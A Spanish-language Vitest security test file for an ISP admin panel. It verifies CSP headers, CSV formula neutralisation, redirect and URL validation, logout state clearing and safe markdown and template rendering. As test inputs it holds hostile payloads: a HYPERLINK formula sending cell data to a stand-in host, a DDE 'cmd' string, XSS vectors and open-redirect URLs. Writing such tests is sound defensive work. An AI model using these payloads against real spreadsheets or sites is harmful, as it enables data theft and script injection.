import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { reiniciarFixtures, sesionFixture } from '~~/fixtures'
import { bd } from '~~/fixtures/bd'
import { CABECERAS_BASE, cspDeHtml, hashScript, politicaCsp, scriptsEnLinea } from '~~/server/utils/cabecerasSeguridad'

/**
 * Auditoría de seguridad del panel, diciembre 2026 (`docs/seguridad/auditoria-2026-12/panel.md`).
 * Cada bloque nombra su hallazgo. Las cabeceras contra el servidor de producción están en
 * `tests/servidor/cabeceras.test.ts`.
 */

describe('PANEL-1 · cabeceras y CSP (funciones puras)', () => {
    it('toda respuesta: sin iframes ajenos, sin sniffing y referer acotado', () => {
        expect(CABECERAS_BASE['X-Frame-Options']).toBe('DENY')
        expect(CABECERAS_BASE['X-Content-Type-Options']).toBe('nosniff')
        expect(CABECERAS_BASE['Referrer-Policy']).toBe('strict-origin-when-cross-origin')
    })

    it('scripts en línea: los ejecutables (incluido importmap) sí; datos JSON y externos no', () => {
        const html = [
            '<script type="importmap">{"imports":{}}</script>',
            '<script type="module" src="/_nuxt/a.js" crossorigin></script>',
            '<script>window.__NUXT__={}</script>',
            '<script type="application/json" id="__NUXT_DATA__">[1]</script>',
        ].join('')
        expect(scriptsEnLinea(html)).toEqual(['{"imports":{}}', 'window.__NUXT__={}'])
    })

    it('CSP: hashes en vez de unsafe-inline, frame-ancestors none, sin plugins ni <base> ajeno', () => {
        const csp = cspDeHtml('<script>window.__NUXT__={}</script>')
        expect(csp).toContain(`script-src 'self' ${hashScript('window.__NUXT__={}')}`)
        expect(csp).toContain('frame-ancestors \'none\'')
        expect(csp).toContain('object-src \'none\'')
        expect(csp).toContain('base-uri \'self\'')
        expect(csp).toContain('form-action \'self\'')
        expect(csp).not.toMatch(/unsafe-(inline|eval)/)
        expect(politicaCsp(['a', 'a'])).toContain('script-src \'self\' a;')
    })
})

describe('PANEL-2 · CSV sin fórmulas (espejo de la exportación de la API)', () => {
    it('neutraliza =, +, -, @, tabulador y retorno al inicio; deja números negativos', () => {
        expect(sinFormula('=HYPERLINK("https://malo.example/?"&A1,"Ver")')).toBe('\'=HYPERLINK("https://malo.example/?"&A1,"Ver")')
        expect(sinFormula('+cmd|\' /C calc\'!A0')).toBe('\'+cmd|\' /C calc\'!A0')
        expect(sinFormula('@SUM(1+1)')).toBe('\'@SUM(1+1)')
        expect(sinFormula('-2+3')).toBe('\'-2+3')
        expect(sinFormula('\t=1')).toBe('\'\t=1')
        expect(sinFormula('-50.00')).toBe('-50.00')
        expect(sinFormula('Ana López')).toBe('Ana López')
    })

    it('textoCsv: la celda peligrosa sale como texto y entre comillas si hace falta', () => {
        expect(textoCsv([['Cliente', 'Monto'], ['=1+1', '-5.00'], ['a,b', 'x']]))
            .toBe('Cliente,Monto\n\'=1+1,-5.00\n"a,b",x')
        expect(celdaCsv('=1+1', true)).toBe('"\'=1+1"')
        expect(celdaCsv(null, true)).toBe('""')
    })

    it('recibos sin factura: el nombre del cliente no se abre como fórmula', () => {
        reiniciarFixtures()
        const base = bd.recibos[0]
        expect(base).toBeDefined()
        const recibo: Recibo = { ...base!, cliente_nombre: '=HYPERLINK("https://malo.example","Pagar aquí")', emitido_por_nombre: '@cajero' }
        const csv = csvRecibos([recibo])
        expect(csv).toContain('"\'=HYPERLINK(""https://malo.example"",""Pagar aquí"")"')
        expect(csv).toContain(',\'@cajero,')
        expect(csv).not.toMatch(/(^|,)=HYPERLINK/m)
    })
})

describe('PANEL-3 · a dónde vuelve el login (?redirect=)', () => {
    it('acepta rutas del panel con su query', () => {
        expect(rutaInternaSegura('/clientes?estado=activo')).toBe('/clientes?estado=activo')
        expect(rutaInternaSegura('/integraciones/iris/autorizar?iris=https%3A%2F%2Firis.example&state=x')).toBe('/integraciones/iris/autorizar?iris=https%3A%2F%2Firis.example&state=x')
    })

    it('rechaza otro sitio en todas sus formas (el navegador lee /\\ y /<TAB>/ como //)', () => {
        for (const ruta of [
            'https://malo.example',
            '//malo.example',
            '/\\malo.example',
            '/\\/malo.example',
            '/\t/malo.example',
            '/\n/malo.example',
            '/\r/malo.example',
            '\\\\malo.example',
            'javascript:alert(1)',
            ' /clientes',
            '',
            ['/clientes'],
            null,
            undefined,
        ]) {
            expect(rutaInternaSegura(ruta), JSON.stringify(ruta)).toBe('/')
        }
        // El canje del autologin usa la misma regla.
        expect(rutaLocalSegura('/\t/malo.example')).toBe('/')
        expect(rutaLocalSegura('/routers/3')).toBe('/routers/3')
    })
})

describe('PANEL-4 · URLs externas que llegan de la API', () => {
    it('solo http(s) sin usuario ni contraseña', () => {
        expect(urlExternaSegura('https://iris.example/sso/entrar#ticket')).toBe('https://iris.example/sso/entrar#ticket')
        expect(urlExternaSegura('https://isp.smartolt.com/onu/details/ABC')).toBe('https://isp.smartolt.com/onu/details/ABC')
        expect(urlExternaSegura('http://192.0.2.10:8080')).toBe('http://192.0.2.10:8080/')
        for (const url of [
            'javascript:alert(document.domain)',
            'JaVaScRiPt:alert(1)',
            'java\tscript:alert(1)',
            ' javascript:alert(1)',
            'data:text/html,<script>alert(1)</script>',
            'vbscript:msgbox(1)',
            'https://usuario:clave@iris.example',
            '/clientes',
            '//malo.example',
            '',
            null,
        ]) {
            expect(urlExternaSegura(url), JSON.stringify(url)).toBeNull()
        }
    })
})

describe('PANEL-5 · cerrar sesión no deja datos de la persona en memoria', () => {
    beforeEach(() => {
        reiniciarFixtures()
        sesionFixture(null)
        limpiarSesionLocal()
    })

    afterEach(() => {
        sesionFixture(null)
        limpiarSesionLocal()
    })

    it('logout vacía cajas, nombres de clientes y empresa elegida; conserva la marca del login', async () => {
        await useAuth().login({ email: 'admin@argos.test', password: 'x' })
        useState<Record<number, string>>('nombres-clientes', () => ({})).value = { 1: 'Ana López' }
        useState<number | null>('comprobantes-pendientes', () => null).value = 4
        const marca = useState<{ nombre: string } | null>('apariencia-publica', () => null)
        marca.value = { nombre: 'ISP de prueba' }

        await useAuth().logout()

        expect(useUsuarioActual().value).toBeNull()
        expect(useCsrf().value).toBeNull()
        expect(useState<Record<number, string>>('nombres-clientes', () => ({})).value).toEqual({})
        expect(useState<number | null>('comprobantes-pendientes', () => null).value).toBeNull()
        expect(useState('apariencia-publica').value).toEqual({ nombre: 'ISP de prueba' })
        marca.value = null
    })
})

describe('Markdown seguro del «Qué cambió» (revisión con cargas de XSS)', () => {
    const textoDe = (markdown: string) => JSON.stringify(markdownSeguro(markdown))

    it('el HTML queda como texto: nunca un bloque que la plantilla pinte como HTML', () => {
        const bloques = markdownSeguro('<img src=x onerror=alert(1)>\n\n<script>alert(1)</script>')
        expect(bloques).toEqual([
            { tipo: 'parrafo', partes: [{ tipo: 'texto', texto: '<img src=x onerror=alert(1)>' }] },
            { tipo: 'parrafo', partes: [{ tipo: 'texto', texto: '<script>alert(1)</script>' }] },
        ])
    })

    it('los enlaces que no son http(s) pierden la URL y quedan como texto', () => {
        for (const url of ['javascript:alert(1)', 'JAVASCRIPT:alert(1)', 'data:text/html,x', 'vbscript:x', '//malo.example', '/ruta']) {
            const partes = enLinea(`[clic](${url})`)
            expect(partes.some(p => p.tipo === 'enlace'), url).toBe(false)
            expect(partes[0], url).toEqual({ tipo: 'texto', texto: 'clic' })
        }
        expect(textoDe('[ok](https://example.com)')).toContain('"url":"https://example.com"')
    })
})

describe('Plantillas de documentos · mismo criterio que la API (pedido de A5)', () => {
    const validar = (html: string) => esquemaPlantillaDocumento.safeParse({ html })

    it('rechaza sin escapar, cambio de delimitadores y parciales, también dentro de secciones', () => {
        for (const html of [
            '<p>{{{cliente.nombre}}}</p>',
            '<p>{{& cliente.nombre}}</p>',
            '{{=<% %>=}}<p><%& cliente.nombre %></p>',
            '<p>{{ = | | = }}</p>',
            '<div>{{> encabezado}}</div>',
            '{{#lineas}}<td>{{{descripcion}}}</td>{{/lineas}}',
            '{{#lineas}}{{>fila}}{{/lineas}}',
            '{{^lineas}}{{=[ ]=}}{{/lineas}}',
        ]) {
            const r = validar(html)
            expect(r.success, html).toBe(false)
            expect(r.error?.issues[0]?.message, html).toBe(MENSAJE_ETIQUETA_PROHIBIDA)
        }
    })

    it('acepta variables escapadas, secciones e invertidas', () => {
        expect(validar('<h1>{{empresa.nombre}}</h1>{{#lineas}}<td>{{descripcion}}</td>{{/lineas}}{{^lineas}}Sin líneas{{/lineas}}{{! comentario }}').success).toBe(true)
    })

    it('el editor avisa antes de guardar: el fixture de la API devuelve el mismo 422', async () => {
        reiniciarFixtures()
        sesionFixture('fixture-admin')
        const r = await useDocumentos().guardarPlantilla('<div>{{> encabezado}}</div>', 1)
        sesionFixture(null)
        expect(r.ok).toBe(false)
        expect(!r.ok && r.problema.errors?.[0]).toMatchObject({ field: 'html', message: MENSAJE_ETIQUETA_PROHIBIDA })
    })
})
